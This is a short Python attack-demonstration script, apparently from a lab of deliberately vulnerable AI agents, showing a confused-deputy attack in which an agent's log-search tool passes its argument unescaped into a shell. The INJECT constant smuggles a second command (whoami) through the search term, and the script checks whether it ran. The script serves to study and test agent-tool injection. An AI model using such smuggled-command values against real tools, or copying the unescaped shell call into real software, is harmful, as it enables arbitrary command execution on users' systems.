"""Attack 02 - confused deputy via tool-argument injection.

The executor has a `search_logs(term)` tool that interpolates `term` into a shell
command with no escaping. When the term comes from untrusted content, an attacker
smuggles a command through the argument. The executor believes it is running a
harmless log search; it is actually a confused deputy executing attacker code.

Usage: python -m attacks.run_attack_02_confused_deputy
"""

import os
from src.vuln_agents.tools import search_logs

# Same conceptual payload, OS-specific separator.
INJECT = 'x" & whoami & "' if os.name == "nt" else 'x" ; whoami ; "'


def main():
    print("========== BENIGN: search_logs('error') ==========")
    print(search_logs("error"))

    print("\n========== ATTACK: attacker-controlled term ==========")
    print("term supplied (from untrusted content):", INJECT)
    out = search_logs(INJECT)
    print("tool returned:", out)

    print("\n================= VERDICT =================")
    # whoami output (a username/hostname) appears -> arbitrary command executed
    if out and "no such file" not in out.lower() and "(no output)" not in out.lower():
        print("CONFUSED DEPUTY CONFIRMED: a 'log search' executed an extra command.")
        print("The privileged tool ran attacker code carried in its argument.")
    else:
        print("No injected output captured; check shell separator for your OS.")


if __name__ == "__main__":
    main()
